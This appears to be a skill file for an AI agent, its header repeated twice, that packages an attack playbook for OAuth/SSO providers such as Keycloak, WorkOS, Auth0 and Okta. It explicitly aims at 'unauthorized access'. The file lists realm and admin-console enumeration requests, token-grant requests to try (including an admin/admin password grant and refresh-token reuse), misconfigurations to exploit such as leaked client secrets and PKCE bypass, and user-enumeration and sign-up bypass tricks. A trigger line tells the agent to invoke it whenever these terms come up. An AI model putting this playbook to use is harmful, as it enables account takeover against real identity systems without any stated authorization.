---
name: oauth-sso-fintech-abuse
description: Exploit OAuth/SSO misconfigurations (Keycloak, WorkOS, Auth0, Okta) for unauthorized access. Use when the user mentions Keycloak, SSO, OAuth abuse, client_secret, realm, OIDC.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: oauth-sso-fintech-abuse
description: Exploit OAuth/SSO misconfigurations (Keycloak, WorkOS, Auth0, Okta) for unauthorized access. Use when the user mentions Keycloak, SSO, OAuth abuse, client_secret, realm, OIDC.
---

# OAuth SSO Fintech Abuse

## Keycloak enumeration
```
GET /auth/realms/{name}                          → realm exists?
GET /auth/realms/{name}/.well-known/openid-configuration  → endpoints
GET /auth/admin/                                 → admin console
GET /auth/realms/{name}/account                  → self-registration?
```

## Token grants to try
```bash
# Password grant (direct login)
POST /auth/realms/{realm}/protocol/openid-connect/token
  grant_type=password&client_id=xxx&username=admin&password=admin

# Client credentials (service account)
POST /auth/realms/{realm}/protocol/openid-connect/token
  grant_type=client_credentials&client_id=xxx&client_secret=yyy

# Refresh token reuse
POST /auth/realms/{realm}/protocol/openid-connect/token
  grant_type=refresh_token&refresh_token=xxx&client_id=xxx
```

## Common misconfigs
- `token_endpoint_auth_methods_supported: ["none"]` → no client_secret needed (PKCE bypass)
- Self-registration enabled → create account, get token
- Dev realm with relaxed policies
- client_secret in JS bundle or ConfigMap
- Redirect URI to localhost (dev leftover)

## WorkOS / Auth0 specific
- User enumeration via email step (password form appears only for existing users)
- Dev AuthKit with more OAuth providers (GitHub, Microsoft)
- Sign-up disabled in UI but API still accepts
